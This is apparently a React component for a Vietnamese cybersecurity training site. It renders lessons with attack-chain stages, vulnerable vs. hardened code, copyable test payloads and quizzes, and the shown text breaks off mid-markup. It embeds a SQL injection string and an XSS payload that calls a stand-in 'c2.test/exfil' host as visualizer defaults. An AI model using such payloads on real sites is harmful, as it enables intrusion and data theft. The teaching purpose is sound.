import { useState, useEffect } from "react"
import { createPortal } from "react-dom"
import { useSearchParams } from "react-router-dom"
import {
  X,
  CheckCircle2,
  Clock,
  Terminal,
  Shield,
  Copy,
  Check,
  ChevronLeft,
  ChevronRight,
  AlertTriangle,
  BookOpen,
  Code2,
  ShieldAlert,
  ShieldCheck,
  Award,
  FileText,
  Compass,
  Lightbulb,
  Search,
  Target,
  FlaskConical,
  Lock,
  Layers,
  RotateCcw,
  Loader2,
} from "lucide-react"
import {
  AstParserVisualizer,
  MemoryLayoutSimulator,
  TlsHandshakeVisualizer,
  AcademicCitationBlock,
} from "../../../components/academic"
import useLearningStore from "../../../stores/useLearningStore"
import useNotificationStore from "../../../stores/useNotificationStore"

// Curated Patched Secure Code Implementations fallback
const SECURE_CODE_MAPPING = {
  s1: `// Hardened CORS Implementation (Strict Whitelist + Origin Vary Header):
const ALLOWED_ORIGINS = new Set([
  'https://bank.com',
  'https://app.bank.com'
]);

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (ALLOWED_ORIGINS.has(origin)) {
    res.header('Access-Control-Allow-Origin', origin);
    res.header('Access-Control-Allow-Credentials', 'true');
    res.header('Vary', 'Origin');
  }
  next();
});`,
  s2: `-- Hardened SQL Defense: Parameterized Prepared Statements
-- User input bound strictly as parameters, never parsed into SQL AST:
PREPARE stmt FROM 
  'SELECT id, email, role FROM system_users 
   WHERE department = ? AND created_by = ? AND status = ?';
EXECUTE stmt USING @dept, @username, @status;
DEALLOCATE PREPARE stmt;`,
  s3: `// Hardened Client-Side Rendering with DOMPurify & TextContent:
import DOMPurify from 'dompurify';

const params = new URLSearchParams(window.location.search);
const redirectTarget = params.get('next');

// SAFE SINK: Using textContent eliminates HTML parser execution entirely
const statusEl = document.getElementById('status-container');
statusEl.textContent = redirectTarget || 'Dashboard Ready';
// If HTML formatting is mandatory, sanitize strictly with DOMPurify:
// statusEl.innerHTML = DOMPurify.sanitize(redirectTarget);`,
}

const ATTACK_CHAIN_STAGES = [
  {
    step: "01",
    phase: "RECON & MAPPING",
    title: "Thu thập & Nhận diện bề mặt tấn công",
    desc: "Phân tích phản hồi giao thức, tiêu đề HTTP/TCP, phiên bản dịch vụ và xác định ranh giới tin cậy (Trust Boundary).",
    telemetry: "HTTP/1.1 200 OK | Server: nginx/1.22 | Access-Control-Allow-Origin: *",
  },
  {
    step: "02",
    phase: "FILTER EVASION",
    title: "Kiểm chứng bộ lọc & Biến đổi ngữ nghĩa",
    desc: "Đánh giá các quy tắc lọc đầu vào (WAF/Regex) và kiểm tra điểm yếu khi phân tách cú pháp giữa dữ liệu và mã lệnh.",
    telemetry: "WAF Inspection: Bypassed via Lexical Delimiter Escape / Token Split",
  },
  {
    step: "03",
    phase: "EXECUTION SINK",
    title: "Kích hoạt tại điểm thực thi (Sink)",
    desc: "Payload chạm tới điểm xử lý nhạy cảm (Database AST, DOM innerHTML, Stack Buffer, hoặc Metadata Service).",
    telemetry: "Execution Sink: [ALERT] Unvalidated user token altered control flow",
  },
  {
    step: "04",
    phase: "REMEDIATION & MITIGATION",
    title: "Vá lỗi kiến trúc & Giám sát SOC",
    desc: "Áp dụng PreparedStatement, cô lập ngữ cảnh, kiểm tra biên bộ nhớ (Stack Canary/NX) và viết luật phát hiện SIEM.",
    telemetry: "Patch Status: Parameterized / Bounds-Checked Defense Enforced",
  },
]

const VALID_TABS = new Set(["theory", "diagram", "code", "quiz"])

/**
 * Matches the current course & lesson topic intelligently to the most relevant
 * Academic Research Visualizer ("ast" | "memory" | "tls") with contextual initial props.
 */
function resolveVisualizerForLesson(course, lesson) {
  const hay = `${course?.id || ""} ${course?.category || ""} ${lesson?.id || ""} ${lesson?.title || ""} ${lesson?.cve || ""} ${lesson?.rfc || ""}`.toLowerCase()

  if (
    course?.category === "reverse" ||
    /stack|buffer|overflow|shellcode|rop|aslr|ghidra|x86_64|cwe-121|cwe-787|nhị phân|ngăn xếp|bộ nhớ/.test(hay)
  ) {
    let initialInputSize = 24
    if (/rop|rip|aslr|tràn bộ đệm|cwe-121/.test(hay)) {
      initialInputSize = 40
    } else if (/kiến trúc|abi|thanh ghi|ghidra/.test(hay)) {
      initialInputSize = 16
    }
    return { type: "memory", initialPayload: "' OR 1=1 --", initialInputSize, initialStep: 0 }
  }

  if (
    course?.category === "network" ||
    course?.id === "mod-sec101" ||
    course?.id === "mod-crypto101" ||
    /tls|ssl|pki|handshake|bắt tay|mật mã|aes|rsa|ecc|hmac|arp|dns|pcap|wireshark|mitm|x\.509/.test(hay)
  ) {
    let initialStep = 0
    if (/hkdf|khóa|diffie|ecdh|rsa|ecc/.test(hay)) {
      initialStep = 2
    } else if (/aes|gcm|aead|hmac|truyền tải/.test(hay)) {
      initialStep = 3
    } else if (/x\.509|pki|ca|serverhello/.test(hay)) {
      initialStep = 1
    }
    return { type: "tls", initialPayload: "' OR 1=1 --", initialInputSize: 16, initialStep }
  }

  if (/xss|dom|innerhtml|cwe-79/.test(hay)) {
    return {
      type: "ast",
      initialPayload: "<img src=x onerror=\"fetch('https://c2.test/exfil')\">",
      initialInputSize: 16,
      initialStep: 0,
    }
  }

  return {
    type: "ast",
    initialPayload: "' OR 1=1 --",
    initialInputSize: 16,
    initialStep: 0,
  }
}

function LessonModalContent({
  course,
  lesson,
  lessonIndex,
  activeTab,
  setActiveTab,
  closeLessonModal,
  nextLesson,
  prevLesson,
  toggleLesson,
  completedLessons,
  launchLessonLab,
  submitQuizAttempt,
  quizResults,
}) {
  const defaultSim = resolveVisualizerForLesson(course, lesson)
  const [selectedChainStep, setSelectedChainStep] = useState(0)
  const [simType, setSimType] = useState(defaultSim.type)
  const [copiedPayload, setCopiedPayload] = useState(false)
  const [selectedAnswers, setSelectedAnswers] = useState({})
  const [quizSubmitted, setQuizSubmitted] = useState(false)
  const [isSubmittingQuiz, setIsSubmittingQuiz] = useState(false)
  const [lastAttemptResult, setLastAttemptResult] = useState(null)
  const [revealedHintTier, setRevealedHintTier] = useState(0)

  const totalLessons = course.syllabus.length
  const isDone = (completedLessons[course.id] || []).includes(lesson.id)
  const quizzes =
    Array.isArray(lesson.quizzes) && lesson.quizzes.length > 0
      ? lesson.quizzes
      : lesson.quiz
      ? [lesson.quiz]
      : []
  const savedQuizResult = quizResults?.[`${course.id}:${lesson.id}`] || null
  const answeredCount = Object.keys(selectedAnswers).length

  const securePatchCode =
    lesson.secureSnippet ||
    SECURE_CODE_MAPPING[lesson.id] ||
    `// Hardened Security Standard Implementation:
// 1. Strict Server-Side Type Validation & Schema Enforcement
// 2. Least-Privilege Execution Environment
// 3. Cryptographic Token Binding & Audit Telemetry Logging
const secureResult = await enforceSecurityGuardrail(userInput, {
  sanitize: true,
  requireAuth: true,
  logContext: { lesson: "${lesson.id}", mitre: "${lesson.mitre || ""}" }
});`

  const handleCopyPayload = () => {
    if (!lesson.payloadExample) return
    navigator.clipboard.writeText(lesson.payloadExample)
    setCopiedPayload(true)
    useNotificationStore
      .getState()
      .info("Đã Sao Chép Payload", "Đã sao chép payload kiểm thử vào clipboard.")
    setTimeout(() => setCopiedPayload(false), 2000)
  }

  const handleSelectOption = (qIdx, optIdx) => {
    if (quizSubmitted || isSubmittingQuiz) return
    setSelectedAnswers((prev) => ({ ...prev, [qIdx]: optIdx }))
  }

  const handleQuizSubmit = async () => {
    if (quizzes.length === 0 || answeredCount < quizzes.length || isSubmittingQuiz) return
    setIsSubmittingQuiz(true)
    try {
      const answersPayload = quizzes.map((q, idx) => ({
        selectedOption: selectedAnswers[idx],
        correctOption: q.correct,
      }))
      const res = await submitQuizAttempt(course.id, lesson, answersPayload)
      setLastAttemptResult(res)
      setQuizSubmitted(true)

      if (res?.lastScore >= 80) {
        useNotificationStore
          .getState()
          .success(
            "Đạt Chuẩn Bài Kiểm Tra!",
            `Điểm lần này: ${res.lastScore}/100 (${res.correctCount}/${res.totalQuestions} câu đúng) · Điểm cao nhất: ${res.bestScore}/100`
          )
      } else {
        useNotificationStore
          .getState()
          .warning(
            "Chưa Đạt Ngưỡng 80/100",
            `Điểm lần này: ${res?.lastScore ?? 0}/100. Điểm cao nhất: ${res?.bestScore ?? 0}/100. Hãy ôn lại và làm lại quiz!`
          )
      }
    } finally {
      setIsSubmittingQuiz(false)
    }
  }

  const handleResetQuiz = () => {
    setSelectedAnswers({})
    setQuizSubmitted(false)
    setLastAttemptResult(null)
    setRevealedHintTier(0)
  }

  return (
    <div
      onClick={(e) => e.stopPropagation()}
      className="relative w-full max-w-5xl max-h-[92vh] bg-t-bg border border-t-border rounded-2xl shadow-2xl flex flex-col overflow-hidden text-t-text"
    >
      {/* ====================================================================
          1. ACADEMIC WORKSPACE MODAL HEADER
         ==================================================================== */}
      <div className="px-5 py-3.5 border-b border-t-border bg-t-surface-2 flex items-center justify-between gap-4">
        <div className="flex items-center gap-2.5 flex-wrap min-w-0">
          <span className="px-2.5 py-1 rounded-md text-xs font-mono-tech font-semibold bg-t-accent-bg text-t-accent border border-t-accent/25 shrink-0">
            {course.code} · BÀI {String(lessonIndex + 1).padStart(2, "0")}/{String(totalLessons).padStart(2, "0")}
          </span>

          <span className="text-[11px] font-mono-tech px-2 py-0.5 rounded bg-t-surface text-t-text-3 border border-t-border hidden sm:inline-block truncate max-w-[260px]">
            {course.track}
          </span>

          {course.cvssBase && (
            <span className="text-[11px] font-mono-tech px-2 py-0.5 rounded bg-t-crit-bg text-t-crit border border-t-crit/25 shrink-0">
              CVSS {course.cvssBase}
            </span>
          )}

          {isDone && (
            <span className="text-[11px] font-mono-tech px-2 py-0.5 rounded bg-t-ok-bg text-t-ok border border-t-ok/25 inline-flex items-center gap-1 shrink-0">
              <CheckCircle2 className="w-3.5 h-3.5" />
              <span>ĐÃ HOÀN THÀNH</span>
            </span>
          )}
        </div>

        <div className="flex items-center gap-2 shrink-0">
          <button
            type="button"
            onClick={() => toggleLesson(course.id, lesson.id)}
            className={`px-3 py-1.5 rounded-lg font-mono-tech text-xs font-semibold transition-colors inline-flex items-center gap-1.5 cursor-pointer border whitespace-nowrap ${
              isDone
                ? "bg-t-ok-bg border-t-ok/25 dark:border-t-ok/30 text-t-ok hover:bg-t-ok-bg"
                : "bg-t-surface border-t-border text-t-text hover:bg-t-hover"
            }`}
          >
            <CheckCircle2 className="w-3.5 h-3.5" />
            <span>{isDone ? "Đã Hoàn Thành" : "Đánh Dấu Xong"}</span>
          </button>

          <button
            type="button"
            onClick={closeLessonModal}
            aria-label="Đóng cửa sổ bài học"
            className="p-1.5 rounded-lg bg-t-surface hover:bg-t-hover text-t-text-3 hover:text-t-text border border-t-border transition-colors cursor-pointer"
            title="Đóng bài học"
          >
            <X className="w-4 h-4" />
          </button>
        </div>
      </div>

      {/* ====================================================================
          2. LESSON TITLE & SCHOLARLY METADATA STRIP
         ==================================================================== */}
      <div className="px-6 py-4 bg-t-surface border-b border-t-border space-y-2.5">
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2">
          <h2
            id="lesson-modal-title"
            className="font-serif-editorial text-xl sm:text-2xl font-medium text-t-text tracking-tight leading-snug"
          >
            {lesson.title}
          </h2>

          <div className="flex items-center gap-1.5 text-xs font-mono-tech text-t-text-3 shrink-0">
            <Clock className="w-3.5 h-3.5 text-t-accent" />
            <span>Thời lượng: {lesson.duration}</span>
          </div>
        </div>

        <div className="flex flex-wrap gap-2 text-[11px] font-mono-tech">
          <span className="px-2.5 py-0.5 rounded bg-t-surface-2 text-t-text border border-t-border">
            Mục tiêu: {lesson.objective}
          </span>
          {lesson.mitre && (
            <span className="px-2.5 py-0.5 rounded bg-t-warn-bg text-t-warn border border-t-warn/25">
              MITRE: {lesson.mitre}
            </span>
          )}
          {lesson.cve && (
            <span className="px-2.5 py-0.5 rounded bg-t-accent-bg text-t-accent border border-t-accent/25">
              {lesson.cve}
            </span>
          )}
        </div>
      </div>

      {/* ====================================================================
          3. TAB NAVIGATION BAR (4 TABS)
         ==================================================================== */}
      <div
        role="tablist"
        aria-label="Nội dung bài học"
        className="flex items-center px-6 border-b border-t-border bg-t-bg gap-2 overflow-x-auto"
      >
        {[
          { id: "theory", label: "Lý thuyết & Ngữ cảnh", icon: BookOpen },
          { id: "diagram", label: "Mô phỏng Cơ chế", icon: FlaskConical },
          { id: "code", label: "Mã nguồn & Bản vá", icon: Code2 },
          { id: "quiz", label: "Kiểm tra Quiz (+50 XP)", icon: FileText },
        ].map((tab) => {
          const Icon = tab.icon
          const isActive = activeTab === tab.id
          return (
            <button
              key={tab.id}
              type="button"
              role="tab"
              aria-selected={isActive}
              onClick={() => setActiveTab(tab.id)}
              className={`py-3 px-3.5 text-xs font-semibold transition-colors border-b-2 inline-flex items-center gap-2 cursor-pointer whitespace-nowrap shrink-0 ${
                isActive
                  ? "border-t-accent text-t-accent bg-t-surface"
                  : "border-transparent text-t-text-3 hover:text-t-text"
              }`}
            >
              <Icon className="w-3.5 h-3.5 shrink-0" />
              <span>{tab.label}</span>
            </button>
          )
        })}
      </div>

      {/* ====================================================================
          4. DYNAMIC TAB CONTENT VIEWPORT
         ==================================================================== */}
      <div className="flex-1 overflow-y-auto p-5 sm:p-7 space-y-6">
        {/* TAB 1: THEORY, ACADEMIC CITATION BLOCK & ATTACK CHAIN */}
        {activeTab === "theory" && (
          <div className="space-y-6">
            {/* Academic Citation Block */}
            <AcademicCitationBlock
              mitre={lesson.mitre || course.mitre || ""}
              cve={lesson.cve || ""}
              rfc={lesson.rfc || course.rfc || ""}
              bloomLevel={lesson.bloomLevel || course.bloomLevel || "Phân tích & Đánh giá"}
              references={lesson.references || course.references || []}
            />

            {/* Formal Theory Monograph */}
            <div className="p-5 rounded-xl bg-t-surface border border-t-border space-y-2.5">
              <div className="flex items-center gap-2 text-t-accent font-mono-tech font-semibold text-xs uppercase tracking-wider">
                <Shield className="w-4 h-4" />
                <span>§01 Chuyên Khảo Lý Thuyết Hình Thức</span>
              </div>
              <p className="text-sm sm:text-[15px] text-t-text leading-[1.7] font-sans">
                {lesson.theory}
              </p>
            </div>

            {/* Interactive 4-Stage Attack Chain Visualizer */}
            <div className="space-y-3">
              <div className="flex items-center justify-between gap-2 flex-wrap">
                <h3 className="text-xs font-mono-tech font-semibold text-t-text-3 uppercase tracking-wider flex items-center gap-2">
                  <Compass className="w-4 h-4 text-t-accent" />
                  <span>§02 Chuỗi Kích Hoạt &amp; Phòng Thủ Đa Tầng</span>
                </h3>
                <button
                  type="button"
                  onClick={() => setActiveTab("diagram")}
                  className="text-xs font-mono-tech font-semibold text-t-accent hover:underline cursor-pointer inline-flex items-center gap-1"
                >
                  <FlaskConical className="w-3.5 h-3.5" />
                  <span>Mở Mô phỏng Cơ chế Tương tác →</span>
                </button>
              </div>

              <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3">
                {ATTACK_CHAIN_STAGES.map((st, idx) => {
                  const isSelected = selectedChainStep === idx
                  return (
                    <button
                      key={st.step}
                      type="button"
                      onClick={() => setSelectedChainStep(idx)}
                      className={`text-left p-3.5 rounded-xl border transition-colors cursor-pointer space-y-1.5 ${
                        isSelected
                          ? "bg-t-surface border-t-accent ring-1 ring-t-accent/25 dark:ring-t-accent/30"
                          : "bg-t-surface-2 dark:bg-t-surface-2/60 hover:bg-t-surface border-t-border"
                      }`}
                    >
                      <div className="flex items-center justify-between gap-1.5">
                        <span
                          className={`text-[10px] font-mono-tech font-bold px-1.5 py-0.5 rounded ${
                            isSelected
                              ? "bg-t-accent text-white"
                              : "bg-t-surface text-t-text-3 border border-t-border"
                          }`}
                        >
                          GIAI ĐOẠN {st.step}
                        </span>
                        <span className="text-[10px] font-mono-tech font-semibold text-t-accent truncate">
                          {st.phase}
                        </span>
                      </div>
                      <h4 className="text-xs font-semibold text-t-text leading-snug line-clamp-2">
                        {st.title}
                      </h4>
                    </button>
                  )
                })}
              </div>

              {/* Selected Stage Detail Inspector */}
              <div className="p-4 rounded-xl bg-t-surface border border-t-border space-y-2.5">
                <div className="flex items-center justify-between text-xs font-mono-tech flex-wrap gap-2">
                  <span className="font-semibold text-t-accent flex items-center gap-2">
                    <Terminal className="w-3.5 h-3.5" />
                    <span>
                      GIAI ĐOẠN {ATTACK_CHAIN_STAGES[selectedChainStep].step}:{" "}
                      {ATTACK_CHAIN_STAGES[selectedChainStep].title}
                    </span>
                  </span>
                  <span className="text-[10px] text-t-text-3">
                    TELEMETRY SNAPSHOT
                  </span>
                </div>
                <p className="text-xs text-t-text-3 leading-relaxed font-sans">
                  {ATTACK_CHAIN_STAGES[selectedChainStep].desc}
                </p>
                <div className="p-3 rounded-lg bg-[#0d1119] border border-t-border font-mono-tech text-[11px] text-emerald-300 overflow-x-auto">
                  <code>{ATTACK_CHAIN_STAGES[selectedChainStep].telemetry}</code>
                </div>
              </div>
            </div>

            {/* Direct Cyber Range Sandbox Trigger Card */}
            <div className="p-4 rounded-xl bg-t-surface-2 border border-t-border flex flex-col sm:flex-row items-start sm:items-center justify-between gap-4">
              <div className="space-y-1">
                <div className="flex items-center gap-2 text-t-text font-mono-tech text-xs font-semibold">
                  <Terminal className="w-4 h-4 text-t-accent" />
                  <span>MÁY ẢO THỰC HÀNH CÔ LẬP (SANDBOX TERMINAL)</span>
                </div>
                <p className="text-xs text-t-text-3">
                  Khởi động phiên Linux Terminal cô lập để trực tiếp kiểm chứng cơ chế và trích xuất bằng chứng trong bài học.
                </p>
              </div>

              <button
                type="button"
                onClick={() => launchLessonLab(course.labId)}
                className="px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white font-semibold text-xs inline-flex items-center gap-2 shrink-0 transition-colors cursor-pointer whitespace-nowrap"
              >
                <Terminal className="w-3.5 h-3.5" />
                <span>Mở Sandbox CLI</span>
              </button>
            </div>
          </div>
        )}

        {/* TAB 2: INTERACTIVE LAB DIAGRAM / MECHANISM VISUALIZER */}
        {activeTab === "diagram" && (
          <div className="space-y-5">
            <div className="p-4 rounded-xl bg-t-surface border border-t-border flex flex-col md:flex-row md:items-center justify-between gap-3">
              <div className="space-y-1">
                <div className="flex items-center gap-2 font-mono-tech text-xs font-semibold text-t-accent">
                  <FlaskConical className="w-4 h-4" />
                  <span>PHÒNG THÍ NGHIỆM TRỰC QUAN CƠ CHẾ HỆ THỐNG</span>
                </div>
                <p className="text-xs text-t-text-3 font-sans">
                  Hệ thống tự động chọn mô hình phù hợp nhất với bài{" "}
                  <strong className="text-t-text">{lesson.title}</strong>. Bạn có thể chuyển đổi qua lại giữa 3 phòng mô phỏng bên cạnh.
                </p>
              </div>

              <div
                role="group"
                aria-label="Chọn mô hình mô phỏng cơ chế"
                className="flex items-center gap-1.5 flex-wrap shrink-0"
              >
                {[
                  { id: "ast", label: "Phân tích AST", icon: Code2 },
                  { id: "memory", label: "Bộ nhớ Stack", icon: Layers },
                  { id: "tls", label: "Bắt tay TLS 1.3", icon: Lock },
                ].map((item) => {
                  const Icon = item.icon
                  const isActive = simType === item.id
                  const isRecommended = defaultSim.type === item.id
                  return (
                    <button
                      key={item.id}
                      type="button"
                      onClick={() => setSimType(item.id)}
                      className={`px-3 py-1.5 rounded-lg text-xs font-mono-tech font-medium inline-flex items-center gap-1.5 transition-colors cursor-pointer whitespace-nowrap border ${
                        isActive
                          ? "bg-t-accent text-white border-t-accent"
                          : "bg-t-surface-2 text-t-text-3 border-t-border hover:text-t-text"
                      }`}
                    >
                      <Icon className="w-3.5 h-3.5 shrink-0" />
                      <span>{item.label}</span>
                      {isRecommended && (
                        <span
                          className={`text-[9px] px-1 py-0.2 rounded ${
                            isActive
                              ? "bg-white/20 text-white"
                              : "bg-t-accent-bg text-t-accent"
                          }`}
                        >
                          Khớp bài
                        </span>
                      )}
                    </button>
                  )
                })}
              </div>
            </div>

            {simType === "ast" && (
              <AstParserVisualizer initialPayload={defaultSim.initialPayload} />
            )}

            {simType === "memory" && (
              <MemoryLayoutSimulator initialInputSize={defaultSim.initialInputSize} />
            )}

            {simType === "tls" && (
              <TlsHandshakeVisualizer initialStep={defaultSim.initialStep} />
            )}
          </div>
        )}

        {/* TAB 3: SIDE-BY-SIDE VULNERABLE VS HARDENED CODE DIFF */}
        {activeTab === "code" && (
          <div className="space-y-6">
            <div className="flex items-center justify-between flex-wrap gap-2">
              <div className="flex items-center gap-2">
                <Code2 className="w-4 h-4 text-t-accent" />
                <h3 className="text-xs font-mono-tech font-semibold text-t-text-3 uppercase tracking-wider">
                  Đối Chiếu Mã Nguồn: Đoạn Code Lỗi vs Bản Vá Phòng Thủ
                </h3>
              </div>
              <span className="text-[11px] font-mono-tech text-t-accent">
                Chuẩn hóa OWASP ASVS &amp; NIST
              </span>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
              {/* Left Pane: Vulnerable Code */}
              <div className="rounded-xl border border-t-crit/25 dark:border-t-crit/30 bg-t-surface overflow-hidden flex flex-col">
                <div className="px-3.5 py-2.5 bg-t-crit-bg border-b border-t-crit/25 flex items-center justify-between text-xs font-mono-tech gap-2">
                  <span className="font-semibold text-t-crit flex items-center gap-1.5">
                    <ShieldAlert className="w-3.5 h-3.5" />
                    <span>VULNERABLE (MÃ NGUỒN LỖI)</span>
                  </span>
                  <span className="text-[10px] px-1.5 py-0.5 rounded bg-t-crit-bg text-t-crit whitespace-nowrap">
                    KHÔNG AN TOÀN
                  </span>
                </div>

                <div className="p-4 bg-[#0d1119] font-mono-tech text-xs text-rose-200 overflow-x-auto flex-1 leading-relaxed whitespace-pre">
                  <code>{lesson.codeSnippet}</code>
                </div>

                <div className="p-3 bg-t-crit-bg border-t border-t-crit/25 dark:border-t-crit/20 text-[11px] font-sans text-t-crit">
                  <strong>Điểm yếu:</strong> Dữ liệu không tin cậy vượt qua ranh giới kiểm soát và tác động trực tiếp đến luồng thực thi.
                </div>
              </div>

              {/* Right Pane: Hardened Secure Patch */}
              <div className="rounded-xl border border-t-ok/25 dark:border-t-ok/30 bg-t-surface overflow-hidden flex flex-col">
                <div className="px-3.5 py-2.5 bg-t-ok-bg border-b border-t-ok/25 flex items-center justify-between text-xs font-mono-tech gap-2">
                  <span className="font-semibold text-t-ok flex items-center gap-1.5">
                    <ShieldCheck className="w-3.5 h-3.5" />
                    <span>HARDENED DEFENSE (BẢN VÁ AN TOÀN)</span>
                  </span>
                  <span className="text-[10px] px-1.5 py-0.5 rounded bg-t-ok-bg text-t-ok whitespace-nowrap">
                    CHUẨN PHÒNG THỦ
                  </span>
                </div>

                <div className="p-4 bg-[#0d1119] font-mono-tech text-xs text-emerald-200 overflow-x-auto flex-1 leading-relaxed whitespace-pre">
                  <code>{securePatchCode}</code>
                </div>

                <div className="p-3 bg-t-ok-bg border-t border-t-ok/25 dark:border-t-ok/20 text-[11px] font-sans text-t-ok">
                  <strong>Khắc phục:</strong> Tách biệt dữ liệu và cấu trúc lệnh, áp dụng whitelist/tham số hóa và ghi nhật ký giám sát.
                </div>
              </div>
            </div>

            {lesson.payloadExample && (
              <div className="p-4 rounded-xl bg-t-surface border border-t-border space-y-2.5">
                <div className="flex items-center justify-between gap-2 flex-wrap">
                  <span className="text-xs font-mono-tech font-semibold text-t-text uppercase tracking-wider flex items-center gap-1.5">
                    <Terminal className="w-3.5 h-3.5 text-t-accent" />
                    <span>Mẫu Kiểm Thử Khai Thác (Test Vector)</span>
                  </span>

                  <button
                    type="button"
                    onClick={handleCopyPayload}
                    className="px-2.5 py-1 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text font-mono-tech text-xs inline-flex items-center gap-1.5 transition-colors cursor-pointer border border-t-border"
                  >
                    {copiedPayload ? (
                      <>
                        <Check className="w-3.5 h-3.5 text-t-ok" />
                        <span className="text-t-ok">Đã sao chép</span>
                      </>
                    ) : (
                      <>
                        <Copy className="w-3.5 h-3.5" />
                        <span>Sao chép Payload</span>
                      </>
                    )}
                  </button>
                </div>

                <div className="p-3 rounded-lg bg-[#0d1119] border border-t-border font-mono-tech text-xs text-amber-300 break-all select-all">
                  <code>{lesson.payloadExample}</code>
                </div>
              </div>
            )}
          </div>
        )}

        {/* TAB 4: TACTICAL QUIZ & KNOWLEDGE CHECK */}
        {activeTab === "quiz" && (
          <div className="space-y-5">
            {quizzes.length > 0 ? (
              <div className="p-5 rounded-xl bg-t-surface border border-t-border space-y-5">
                {/* Quiz Header & Best Score Banner */}
                <div className="flex items-center justify-between gap-3 flex-wrap pb-3 border-b border-t-border">
                  <div className="space-y-0.5">
                    <span className="text-xs font-mono-tech font-semibold text-t-accent uppercase tracking-wider flex items-center gap-1.5">
                      <FileText className="w-4 h-4" />
                      <span>Thẩm Định Kiến Thức Chuyên Môn</span>
                    </span>
                    <p className="text-[11px] font-mono-tech text-t-text-3">
                      {quizzes.length} câu hỏi · Ngưỡng đạt bài: &gt;= 80/100 · Làm lại lấy điểm cao nhất
                    </p>
                  </div>

                  <div className="flex items-center gap-2 flex-wrap">
                    {savedQuizResult ? (
                      <>
                        <span
                          className={`text-xs font-mono-tech font-semibold px-2.5 py-1 rounded-md border ${
                            savedQuizResult.bestScore >= 80
                              ? "bg-t-ok-bg text-t-ok border-t-ok/25 dark:border-t-ok/30"
                              : "bg-t-crit-bg text-t-crit border-t-crit/25 dark:border-t-crit/30"
                          }`}
                        >
                          Điểm cao nhất: {savedQuizResult.bestScore}/100 ·{" "}
                          {savedQuizResult.bestScore >= 80 ? "Đạt" : "Chưa đạt"}
                        </span>
                        <span className="text-[11px] font-mono-tech text-t-text-3">
                          ({savedQuizResult.attemptCount} lần làm)
                        </span>
                      </>
                    ) : (
                      <span className="text-xs font-mono-tech text-t-warn font-semibold flex items-center gap-1">
                        <Award className="w-3.5 h-3.5" />
                        <span>Chưa làm quiz</span>
                      </span>
                    )}
                  </div>
                </div>

                {/* Multi-Question List */}
                <div className="space-y-5">
                  {quizzes.map((q, qIdx) => {
                    const selectedIdx = selectedAnswers[qIdx]
                    const isQuestionCorrect = selectedIdx === q.correct

                    return (
                      <div
                        key={qIdx}
                        className="p-4 rounded-xl bg-t-bg border border-t-border space-y-3"
                      >
                        <div className="flex items-center justify-between gap-2 text-xs font-mono-tech">
                          <span className="font-semibold text-t-accent">
                            Câu {qIdx + 1} / {quizzes.length}
                          </span>
                          {quizSubmitted && (
                            <span
                              className={`px-2 py-0.5 rounded text-[10px] font-bold border ${
                                isQuestionCorrect
                                  ? "bg-t-ok-bg text-t-ok border-t-ok/25 dark:border-t-ok/30"
                                  : "bg-t-crit-bg text-t-crit border-t-crit/25 dark:border-t-crit/30"
                              }`}
                            >
                              {isQuestionCorrect ? "ĐÚNG" : "SAI"}
                            </span>
                          )}
                        </div>

                        <h3 className="font-serif-editorial text-base sm:text-lg font-medium text-t-text leading-relaxed">
                          {q.question}
                        </h3>

                        <div className="space-y-2 pt-1">
                          {q.options.map((opt, optIdx) => {
                            const isSelected = selectedIdx === optIdx
                            const isCorrect = optIdx === q.correct

                            let style =
                              "bg-t-surface hover:bg-t-hover border-t-border text-t-text"

                            if (!quizSubmitted && isSelected) {
                              style =
                                "bg-t-accent-bg border-t-accent text-t-accent font-semibold ring-1 ring-t-accent/30"
                            } else if (quizSubmitted) {
                              if (isCorrect) {
                                style =
                                  "bg-t-ok-bg border-t-ok text-t-ok font-semibold"
                              } else if (isSelected) {
                                style =
                                  "bg-t-crit-bg border-t-crit text-t-crit"
                              } else {
                                style =
                                  "bg-t-surface-2 dark:bg-t-surface-2/50 border-t-border text-t-text-3 opacity-60"
                              }
                            }

                            return (
                              <button
                                key={optIdx}
                                type="button"
                                disabled={quizSubmitted || isSubmittingQuiz}
                                onClick={() => handleSelectOption(qIdx, optIdx)}
                                className={`w-full text-left p-3 rounded-xl border text-xs sm:text-sm transition-colors flex items-start gap-3 cursor-pointer disabled:cursor-default ${style}`}
                              >
                                <span
                                  className={`font-mono-tech text-xs font-bold px-2 py-0.5 rounded border shrink-0 ${
                                    !quizSubmitted && isSelected
                                      ? "bg-t-accent text-white border-t-accent"
                                      : "bg-t-surface border-t-border text-t-text-3"
                                  }`}
                                >
                                  {String.fromCharCode(65 + optIdx)}
                                </span>
                                <span className="flex-1 leading-relaxed">{opt}</span>
                              </button>
                            )
                          })}
                        </div>

                        {quizSubmitted && q.explanation && (
                          <div className="p-3 rounded-lg bg-t-surface border border-t-border text-xs text-t-text leading-relaxed font-sans">
                            <strong className="font-mono-tech text-[11px] uppercase tracking-wide text-t-accent mr-1.5">
                              Giải thích:
                            </strong>
                            {q.explanation}
                          </div>
                        )}
                      </div>
                    )
                  })}
                </div>

                {/* Submit Quiz Bar */}
                {!quizSubmitted && (
                  <div className="pt-2 flex flex-col sm:flex-row items-center justify-between gap-3 border-t border-t-border">
                    <span className="text-xs font-mono-tech text-t-text-3">
                      Đã chọn: <strong>{answeredCount}/{quizzes.length}</strong> câu hỏi
                    </span>
                    <button
                      type="button"
                      disabled={answeredCount < quizzes.length || isSubmittingQuiz}
                      onClick={handleQuizSubmit}
                      className="w-full sm:w-auto px-5 py-2.5 rounded-xl bg-t-accent hover:bg-t-accent-hover disabled:opacity-45 text-white font-semibold text-xs inline-flex items-center justify-center gap-2 transition-colors cursor-pointer disabled:cursor-not-allowed"
                    >
                      {isSubmittingQuiz ? (
                        <>
                          <Loader2 className="w-4 h-4 animate-spin" />
                          <span>Đang chấm điểm...</span>
                        </>
                      ) : (
                        <>
                          <CheckCircle2 className="w-4 h-4" />
                          <span>Nộp Bài Quiz ({answeredCount}/{quizzes.length})</span>
                        </>
                      )}
                    </button>
                  </div>
                )}

                {/* Progressive Hint Tiers */}
                <div className="pt-3 border-t border-t-border space-y-2.5">
                  <div className="flex items-center justify-between text-xs font-mono-tech flex-wrap gap-2">
                    <span className="text-t-text-3 flex items-center gap-1.5">
